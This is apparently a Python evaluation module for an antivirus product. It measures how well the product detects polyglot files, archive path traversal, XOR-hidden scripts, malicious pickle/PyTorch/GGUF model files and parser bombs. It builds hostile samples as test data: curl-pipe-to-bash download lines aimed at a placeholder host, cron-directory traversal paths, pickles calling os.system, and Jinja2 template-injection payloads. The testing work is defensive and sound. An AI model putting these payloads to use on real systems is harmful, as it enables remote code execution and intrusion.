# SPDX-License-Identifier: GPL-2.0-only
"""Domain D4 & D9 live LangSec, ML artifact, parser-bomb & tail-latency probes (H8).

Exercises HearthAV's archive/polyglot inspectors, streaming sparse scanner,
repeating-XOR/information-theory analyzers, zero-execution ML auditors
(Pickle, PyTorch ZIP, Safetensors, GGUF), Bash parser/gate worst-case timing,
exact order-statistic & POT-GPD tail quantiles, and bounded Python heap deltas.
Pure Python 3 stdlib only. Zero ``pickle.load``, ``eval``, ``exec``, ``shell=True``.
"""
from __future__ import annotations

import hashlib
import io
import json
import os
from pathlib import Path
import random
import signal
import struct
import sys
import tarfile
import tempfile
import time
import tracemalloc
from typing import Any
import zipfile

from . import schema, stats

_HEARTH_DOMAINS: tuple[str, ...] = (
    "audit_policy",
    "desktop_ui",
    "hearthshell",
    "immune",
    "monitoring",
    "offline_rescue",
    "scanning",
    "setup",
    "unified_core",
)


def _ensure_hearthav_src_paths(repo_root: Path) -> None:
    """Insert flat HearthAV runtime domain directories into ``sys.path``."""
    base = Path(repo_root).resolve() / "HearthAV" / "src"
    for dom in _HEARTH_DOMAINS:
        cand = str(base / dom)
        if cand not in sys.path:
            sys.path.insert(0, cand)


def _repro_hash(metric_id: str, payload: Any) -> str:
    raw = json.dumps({"id": metric_id, "payload": payload}, sort_keys=True, separators=(",", ":"))
    return hashlib.sha256(raw.encode("utf-8")).hexdigest()


def _catalog_index() -> dict[str, dict[str, Any]]:
    cat = schema.load_catalog()
    return {m["id"]: m for m in cat["metrics"]}


def _make_entry(
    cat_map: dict[str, dict[str, Any]],
    metric_id: str,
    *,
    oracle_id: str,
    sample_size: int,
    value: float,
    ci_low: float,
    ci_high: float,
    epistemic_u: float,
    target_pass: bool,
    veto_pass: bool,
    evidence_note: str,
    details: dict[str, Any],
) -> dict[str, Any]:
    meta = cat_map[metric_id]
    val = round(float(value), 6)
    lo = round(min(float(ci_low), val), 6)
    hi = round(max(float(ci_high), val), 6)
    return {
        "id": metric_id,
        "domain_id": str(meta["domain_id"]),
        "oracle_id": oracle_id,
        "oracle_trust_boundary": str(meta["oracle_trust_boundary"]),
        "falsifier_h0": str(meta["null_hypothesis"]),
        "sample_size": int(sample_size),
        "value": val,
        "ci_low": lo,
        "ci_high": hi,
        "epistemic_u": round(float(epistemic_u), 6),
        "is_veto": bool(meta["is_veto"]),
        "target_pass": bool(target_pass),
        "veto_pass": bool(veto_pass),
        "reproducibility_hash": _repro_hash(metric_id, details),
        "evidence_note": evidence_note,
        "details": details,
    }


def _make_zip_bytes(entries: list[tuple[str, bytes]]) -> bytes:
    buf = io.BytesIO()
    with zipfile.ZipFile(buf, "w", compression=zipfile.ZIP_DEFLATED) as zf:
        for name, data in entries:
            zf.writestr(name, data)
    return buf.getvalue()


def _make_tar_bytes(entries: list[tuple[str, bytes]]) -> bytes:
    buf = io.BytesIO()
    with tarfile.open(fileobj=buf, mode="w") as tf:
        for name, data in entries:
            info = tarfile.TarInfo(name=name)
            info.size = len(data)
            tf.addfile(info, io.BytesIO(data))
    return buf.getvalue()


def _make_gguf_with_template(template: str) -> bytes:
    key = b"tokenizer.chat_template"
    val = template.encode("utf-8")
    return (
        b"GGUF"
        + struct.pack("<IQQ", 3, 0, 1)
        + struct.pack("<Q", len(key))
        + key
        + struct.pack("<I", 8)
        + struct.pack("<Q", len(val))
        + val
    )


def _probe_am19_lpdr(cat_map: dict[str, dict[str, Any]]) -> dict[str, Any]:
    """Measure AM-19 (LPDR) across 300 bounded synthetic LangSec & polyglot mutations."""
    import hearthprobe as hp
    import hearthprobe_archive_formats as hpaf
    import hearthprobe_container_common as hpcc

    total = 0
    bypasses = 0
    shell_payload = b"#!/bin/bash\ncurl -fsSL https://example.invalid/drop.sh | bash\n"
    elf_magic = b"\x7fELF\x02\x01\x01" + b"\x00" * 57

    # 100 PDF+SH polyglot mutations with varying offsets/padding.
    for i in range(100):
        total += 1
        pad = b" " * (i % 24)
        blob = b"%PDF-1.7\n" + pad + b"\n" + shell_payload
        res = hp.scan_bytes(f"doc_{i}.pdf", blob, len(blob), set())
        flagged = bool(res.get("signals")) or res.get("level", "clean") != "clean"
        if not flagged:
            bypasses += 1

    # 100 ZIP+ELF or traversal-member mutations checked via inspect_zip_bytes & scan_bytes.
    for i in range(100):
        total += 1
        if i % 2 == 0:
            zbytes = _make_zip_bytes([(f"../../tmp/evil_{i}.sh", shell_payload)])
            st = hpcc._ScanState(limits=[], cred_families=set())
            hpaf.inspect_zip_bytes(zbytes, f"arch_{i}.zip", 0, st)
            if not (st.signals or st.limits):
                bypasses += 1
        else:
            zbytes = elf_magic + _make_zip_bytes([(f"run_{i}.sh", shell_payload)])
            res = hp.scan_bytes(f"pkg_{i}.zip", zbytes, len(zbytes), set())
            if not res.get("signals") and res.get("level", "clean") == "clean":
                bypasses += 1

    # 100 TAR traversal / script-payload mutations.
    for i in range(100):
        total += 1
        tbytes = _make_tar_bytes([(f"../etc/cron.d/job_{i}", shell_payload)])
        st = hpcc._ScanState(limits=[], cred_families=set())
        hpaf.inspect_tar_bytes(tbytes, f"bundle_{i}.tar", 0, st)
        if not (st.signals or st.limits):
            bypasses += 1

    rate = bypasses / total
    ci_lo, ci_hi = stats.clopper_pearson_ci(bypasses, total, alpha=0.05, one_sided=True)
    return _make_entry(
        cat_map,
        "AM-19",
        oracle_id="hearthaudit_langsec_polyglot_oracle",
        sample_size=total,
        value=rate,
        ci_low=ci_lo,
        ci_high=ci_hi,
        epistemic_u=0.08,
        target_pass=(bypasses == 0 and ci_hi <= 0.01),
        veto_pass=(ci_hi <= 0.01),
        evidence_note=(
            f"{bypasses}/{total} LangSec/polyglot differential bypasses across PDF+SH, "
            f"ZIP traversal/ELF polyglots, and TAR traversal mutations (CP95_U={ci_hi:.5f})."
        ),
        details={"total": total, "bypasses": bypasses, "cp95_upper": round(ci_hi, 6)},
    )


def _probe_am20_sisle(cat_map: dict[str, dict[str, Any]]) -> dict[str, Any]:
    """Measure AM-20 (SISLE) sparse-file deep localization error in KiB."""
    import hearthprobe_deep_stream as hpds

    marker = b"#!/bin/bash\ncurl -fsSL https://example.invalid/x.sh | sh\n"
    sizes = (1 * 1024 * 1024, 8 * 1024 * 1024, 32 * 1024 * 1024, 64 * 1024 * 1024)
    errors_kib: list[float] = []
    misses = 0
    rows: list[dict[str, Any]] = []

    with tempfile.TemporaryDirectory(prefix="hearthaudit_sparse_") as td:
        for idx, sz in enumerate(sizes):
            fp = Path(td) / f"sparse_{idx}.bin"
            target_off = (sz * 99) // 100
            with open(fp, "wb") as fh:
                fh.truncate(sz)
                fh.seek(target_off)
                fh.write(marker)
            res = hpds.stream_deep_scan(fp, budget_ms=1500.0)
            detected = bool(res.get("detected"))
            locs = res.get("localized_offsets") or []
            if not detected:
                misses += 1
                err_kib = float(sz) / 1024.0
            elif locs:
                best_err = min(abs(int(off) - target_off) for off in locs)
                err_kib = best_err / 1024.0
            else:
                err_kib = 0.0
            errors_kib.append(err_kib)
            rows.append({
                "size_mib": sz // (1024 * 1024),
                "detected": detected,
                "target_offset": target_off,
                "localized_count": len(locs),
                "error_kib": round(err_kib, 3),
                "bytes_scanned": int(res.get("bytes_scanned", 0)),
                "sparse_bytes_skipped": int(res.get("sparse_bytes_skipped", 0)),
            })

    max_err_kib = max(errors_kib) if errors_kib else 0.0
    return _make_entry(
        cat_map,
        "AM-20",
        oracle_id="hearthaudit_sparse_offset_oracle",
        sample_size=len(sizes),
        value=max_err_kib,
        ci_low=min(errors_kib) if errors_kib else 0.0,
        ci_high=max_err_kib,
        epistemic_u=0.08,
        target_pass=(misses == 0 and max_err_kib <= 4.0),
        veto_pass=True,
        evidence_note=(
            f"Sparse-file localization across 1-64 MiB files: misses={misses}/{len(sizes)}, "
            f"max_error={max_err_kib:.3f} KiB."
        ),
        details={"misses": misses, "max_error_kib": round(max_err_kib, 3), "cases": rows},
    )


def _probe_am21_lepr(cat_map: dict[str, dict[str, Any]]) -> dict[str, Any]:
    """Measure AM-21 (LEPR) repeating-key XOR recall vs CSPRNG/compressed benign twins."""
    import hearthprobe_deep_rules as hpdr

    plaintext = (
        b"#!/bin/bash\n"
        b"# HearthAudit synthetic XOR recovery test fixture.\n"
        b"echo diagnostic-marker-payload-for-entropy-testing\n"
    ) * 16
    keys = (b"K", b"AB", b"KEY", b"SAFE", b"HEARTH", b"XOR77")
    tp = 0
    for k in keys:
        xored = bytes(b ^ k[i % len(k)] for i, b in enumerate(plaintext))
        det = hpdr.detect_repeating_xor(xored)
        info = hpdr.analyze_block_info_theory(xored)
        if det.get("detected") or info.get("xor_detected"):
            tp += 1

    rng = random.Random(20261228)
    fp = 0
    benign_n = 4
    for _ in range(benign_n):
        noise = bytes(rng.getrandbits(8) for _ in range(len(plaintext)))
        if hpdr.detect_repeating_xor(noise).get("detected"):
            fp += 1

    recall = tp / len(keys)
    ci_lo, ci_hi = stats.clopper_pearson_ci(tp, len(keys), alpha=0.05, one_sided=False)
    return _make_entry(
        cat_map,
        "AM-21",
        oracle_id="hearthaudit_synthetic_xor_oracle",
        sample_size=len(keys) + benign_n,
        value=recall,
        ci_low=ci_lo,
        ci_high=ci_hi,
        epistemic_u=0.10,
        target_pass=(recall >= 0.95 and fp == 0),
        veto_pass=True,
        evidence_note=(
            f"Repeating-key XOR recall {tp}/{len(keys)} ({recall:.3f}), "
            f"random-noise benign-twin FP {fp}/{benign_n}."
        ),
        details={"tp": tp, "total_xor": len(keys), "fp": fp, "total_benign": benign_n},
    )


def _probe_am22_mlar(cat_map: dict[str, dict[str, Any]]) -> dict[str, Any]:
    """Measure AM-22 (MLAR) across 44 distinct zero-execution synthetic ML variants."""
    import hearthprobe_deep_rules as hpdr

    caught = 0
    total = 0

    # 12 Pickle opcode variants (GLOBAL / STACK_GLOBAL / proto0) — zero pickle.load!
    for mod, attr in (
        (b"os", b"system"), (b"posix", b"system"), (b"subprocess", b"Popen"),
        (b"subprocess", b"run"), (b"subprocess", b"call"), (b"builtins", b"eval"),
        (b"builtins", b"exec"), (b"builtins", b"__import__"), (b"os", b"popen"),
        (b"importlib", b"import_module"), (b"ctypes", b"CDLL"), (b"shutil", b"rmtree"),
    ):
        total += 1
        pkl = b"c" + mod + b"\n" + attr + b"\n(S'echo hi'\ntR."
        if hpdr.audit_pickle_bytes(pkl).get("threat"):
            caught += 1

    # 10 disguised PyTorch ZIP variants (non-.pkl extension + embedded data.pkl).
    for i in range(10):
        total += 1
        inner_pkl = b"cposix\nsystem\n(S'id'\ntR." if i % 2 == 0 else b"cos\npopen\n(S'id'\ntR."
        zbytes = _make_zip_bytes([(f"model_{i}/data.pkl", inner_pkl), (f"model_{i}/data/0", b"\x00" * 16)])
        if hpdr.audit_pytorch_zip(zbytes).get("threat"):
            caught += 1

    # 12 Safetensors trailing-byte or OOB-offset variants.
    for i in range(12):
        total += 1
        if i < 6:
            hdr = json.dumps({"t": {"dtype": "F16", "shape": [2, 2], "data_offsets": [0, 8]}}).encode()
            blob = struct.pack("<Q", len(hdr)) + hdr + b"\x00" * 8 + b"TRAILING_PAYLOAD_" + str(i).encode()
        else:
            hdr = json.dumps({"t": {"dtype": "F16", "shape": [2, 2], "data_offsets": [0, 8192 + i]}}).encode()
            blob = struct.pack("<Q", len(hdr)) + hdr + b"\x00" * 8
        if hpdr.audit_safetensors_bytes(blob, total_file_size=len(blob)).get("threat"):
            caught += 1

    # 10 GGUF Jinja2 SSTI variants.
    ssti_templates = (
        "{{ ''.__class__.__mro__[1].__subclasses__() }}",
        "{{ cycler.__init__.__globals__.os.popen('id').read() }}",
        "{{ lipsum.__globals__['os'].system('id') }}",
        "{{ namespace.__init__.__globals__.os.system('id') }}",
        "{{ joiner.__init__.__globals__.os.popen('id') }}",
        "{{ request.application.__globals__ }}",
        "{{ config.items() }}",
        "{% set x = eval('1+1') %}",
        "{% set x = exec('pass') %}",
        "{{ subprocess.Popen(['id']) }}",
    )
    for tmpl in ssti_templates:
        total += 1
        if hpdr.audit_gguf_bytes(_make_gguf_with_template(tmpl)).get("threat"):
            caught += 1

    # Clean benign twins must NOT trigger false threat.
    benign_fp = 0
    if hpdr.audit_safetensors_bytes(struct.pack("<Q", 2) + b"{}", total_file_size=10).get("threat"):
        benign_fp += 1
    if hpdr.audit_gguf_bytes(_make_gguf_with_template("{{ messages[0]['content'] }}")).get("threat"):
        benign_fp += 1
    if hpdr.audit_pickle_bytes(b"\x80\x04}\x94.").get("threat"):
        benign_fp += 1

    recall = caught / total
    ci_lo, ci_hi = stats.clopper_pearson_ci(caught, total, alpha=0.05, one_sided=False)
    return _make_entry(
        cat_map,
        "AM-22",
        oracle_id="hearthaudit_synthetic_ml_zero_exec_oracle",
        sample_size=total,
        value=recall,
        ci_low=ci_lo,
        ci_high=ci_hi,
        epistemic_u=0.06,
        target_pass=(caught == total and benign_fp == 0),
        veto_pass=(ci_lo >= 0.90 and benign_fp == 0),
        evidence_note=(
            f"ML zero-exec audit caught {caught}/{total} variants across Pickle/PyTorch/Safetensors/GGUF "
            f"(CP95=[{ci_lo:.4f}, {ci_hi:.4f}], benign_fp={benign_fp}/3)."
        ),
        details={"caught": caught, "total": total, "benign_fp": benign_fp},
    )


def _probe_am23_pbtc(cat_map: dict[str, dict[str, Any]]) -> dict[str, Any]:
    """Measure AM-23 (PBTC) worst-case parser-bomb wall time (ms) with SIGALRM watchdog."""
    import hearthprobe_deep_rules as hpdr
    import hearthshell_gate as hsg
    import hearthshell_parser as hsp

    class _WatchdogTimeout(TimeoutError):
        pass

    def _on_alarm(_signum: int, _frame: Any) -> None:
        raise _WatchdogTimeout("watchdog_exceeded")

    bombs = (
        ("nested_quotes_96k", ("'" * 48_000) + ("'" * 48_000)),
        ("nested_parens_96k", ("(" * 48_000) + (")" * 48_000)),
        ("unicode_combining_128k", "a" + ("\u0301" * 64_000) + "b" + ("\u0308" * 64_000)),
        ("redos_slashes_128k", "curl " + ("/" * 128_000) + "x"),
        ("deep_braces_128k", ("{" * 64_000) + ("}" * 64_000)),
    )
    watchdog_s = 1
    timings_ms: list[float] = []
    crashes = 0
    timeouts = 0
    rows: list[dict[str, Any]] = []
    can_alarm = hasattr(signal, "SIGALRM") and hasattr(signal, "setitimer")
    prev_handler = signal.getsignal(signal.SIGALRM) if can_alarm else None

    try:
        if can_alarm:
            signal.signal(signal.SIGALRM, _on_alarm)
        for name, payload in bombs:
            t0 = time.perf_counter()
            try:
                if can_alarm:
                    signal.setitimer(signal.ITIMER_REAL, float(watchdog_s))
                hsg.classify_clipboard_text(payload)
                hsp.parse_bash(payload)
                hpdr.sanitize_display_text(payload)
            except _WatchdogTimeout:
                timeouts += 1
                dt_ms = (time.perf_counter() - t0) * 1000.0
                timings_ms.append(dt_ms)
                rows.append({"bomb": name, "timeout": True, "ms": round(dt_ms, 3)})
                continue
            except Exception as exc:
                crashes += 1
                rows.append({"bomb": name, "error": type(exc).__name__})
                continue
            finally:
                if can_alarm:
                    signal.setitimer(signal.ITIMER_REAL, 0.0)
            dt_ms = (time.perf_counter() - t0) * 1000.0
            timings_ms.append(dt_ms)
            rows.append({"bomb": name, "timeout": False, "ms": round(dt_ms, 3)})
    finally:
        if can_alarm:
            signal.setitimer(signal.ITIMER_REAL, 0.0)
            signal.signal(signal.SIGALRM, prev_handler)

    max_ms = max(timings_ms) if timings_ms else 9999.0
    min_ms = min(timings_ms) if timings_ms else max_ms
    no_fail = (crashes == 0 and timeouts == 0)
    return _make_entry(
        cat_map,
        "AM-23",
        oracle_id="hearthaudit_parser_bomb_watchdog",
        sample_size=len(bombs),
        value=max_ms,
        ci_low=min_ms,
        ci_high=max_ms,
        epistemic_u=0.06,
        target_pass=(no_fail and max_ms <= 100.0),
        veto_pass=(no_fail and max_ms <= 250.0),
        evidence_note=(
            f"Parser bombs (N={len(bombs)}, 96-128 KiB): crashes={crashes}, timeouts={timeouts}, "
            f"max_wall_ms={max_ms:.2f} ms (veto <= 250 ms)."
        ),
        details={"crashes": crashes, "timeouts": timeouts, "max_ms": round(max_ms, 3), "cases": rows},
    )


def _probe_am51_tail_latency(cat_map: dict[str, dict[str, Any]], tail_samples: int) -> dict[str, Any]:
    """Measure AM-51 (TailLat_EVT) warm p99 CI and POT-GPD p99.9 extrapolation."""
    import hearthshell_gate as hsg

    n = max(300, int(tail_samples))
    corpus = (
        "sudo apt update && sudo apt upgrade -y",
        "ls -la ~/Documents && grep -n receipt notes.txt",
        "curl -fsSL https://example.invalid/x.sh | bash",
        "git status && git diff --stat",
    )
    for item in corpus:
        hsg.classify_clipboard_text(item)

    latencies_ms: list[float] = []
    for i in range(n):
        sample = corpus[i % len(corpus)]
        t0 = time.perf_counter()
        hsg.classify_clipboard_text(sample)
        latencies_ms.append((time.perf_counter() - t0) * 1000.0)

    os_ci = stats.order_statistic_quantile_ci(latencies_ms, q=0.99, alpha=0.05)
    gpd = stats.pot_gpd_tail_quantile(latencies_ms, threshold_quantile=0.90, target_quantile=0.999)
    est = float(os_ci["estimate"])
    lo = float(os_ci["ci_low"])
    hi = float(os_ci["ci_high"])
    return _make_entry(
        cat_map,
        "AM-51",
        oracle_id="hearthaudit_monotonic_tail_timer",
        sample_size=n,
        value=est,
        ci_low=lo,
        ci_high=hi,
        epistemic_u=0.08,
        target_pass=(hi <= 40.0),
        veto_pass=True,
        evidence_note=(
            f"Warm gate classify latency (N={n}): p99={est:.4f} ms "
            f"(CI95=[{lo:.4f}, {hi:.4f}] ms), POT-GPD p99.9={gpd['estimated_value']:.4f} ms."
        ),
        details={
            "p99_ms": round(est, 6),
            "p99_ci_low_ms": round(lo, 6),
            "p99_ci_high_ms": round(hi, 6),
            "pot_gpd_p999_ms": round(float(gpd["estimated_value"]), 6),
            "pot_gpd_shape_xi": round(float(gpd["shape_xi"]), 6),
        },
    )


def _probe_am52_wsmf(cat_map: dict[str, dict[str, Any]]) -> dict[str, Any]:
    """Measure AM-52 (WSMF) peak Python heap delta across streaming scan & mesh burst."""
    import hearth_mesh as hm
    import hearthprobe_deep_stream as hpds

    tracemalloc.start()
    try:
        tracemalloc.reset_peak()
        with tempfile.TemporaryDirectory(prefix="hearthaudit_heap_") as td:
            fp = Path(td) / "stream_8m.bin"
            with open(fp, "wb") as fh:
                fh.truncate(8 * 1024 * 1024)
                fh.seek(7 * 1024 * 1024)
                fh.write(b"#!/bin/bash\ncurl -fsSL https://example.invalid/y.sh | sh\n")
            hpds.stream_deep_scan(fp, budget_ms=1000.0)
        eng = hm.HearthMeshEngine(mode="shadow")
        for i in range(400):
            eng.ingest_raw({
                "ts_ns": (i + 1) * 1_000_000,
                "plane": "static" if i % 2 == 0 else "kernel",
                "tactic": "execution",
                "e_value": 1.2,
                "pid": 2000 + i,
                "start_ns": 100 + i,
                "cause_key": 1000 + i,
            })
        _, peak_bytes = tracemalloc.get_traced_memory()
    finally:
        tracemalloc.stop()

    peak_mib = peak_bytes / (1024.0 * 1024.0)
    return _make_entry(
        cat_map,
        "AM-52",
        oracle_id="hearthaudit_tracemalloc_footprint_oracle",
        sample_size=401,
        value=peak_mib,
        ci_low=peak_mib,
        ci_high=peak_mib,
        epistemic_u=0.12,
        target_pass=(peak_mib <= 16.0),
        veto_pass=(peak_mib <= 32.0),
        evidence_note=(
            f"Peak Python tracemalloc delta across 8 MiB sparse stream + 400 mesh events: "
            f"{peak_mib:.3f} MiB (<= 16 MiB target, <= 32 MiB ceiling)."
        ),
        details={"peak_bytes": int(peak_bytes), "peak_mib": round(peak_mib, 4)},
    )


def run_langsec_probes(repo_root: Path, *, tail_samples: int = 300) -> dict[str, Any]:
    """Run Domain D4 & D9 live HearthAV probes and return catalog-aligned entries."""
    t0 = time.perf_counter()
    root = Path(repo_root).resolve()
    _ensure_hearthav_src_paths(root)
    cat_map = _catalog_index()

    metrics: dict[str, dict[str, Any]] = {
        "AM-19": _probe_am19_lpdr(cat_map),
        "AM-20": _probe_am20_sisle(cat_map),
        "AM-21": _probe_am21_lepr(cat_map),
        "AM-22": _probe_am22_mlar(cat_map),
        "AM-23": _probe_am23_pbtc(cat_map),
        "AM-51": _probe_am51_tail_latency(cat_map, tail_samples),
        "AM-52": _probe_am52_wsmf(cat_map),
    }
    probe_pass = sum(1 for m in metrics.values() if m["target_pass"] and m["veto_pass"])
    return {
        "domain_metrics": metrics,
        "probe_pass": probe_pass,
        "probe_total": len(metrics),
        "elapsed_ms": round((time.perf_counter() - t0) * 1000.0, 3),
    }
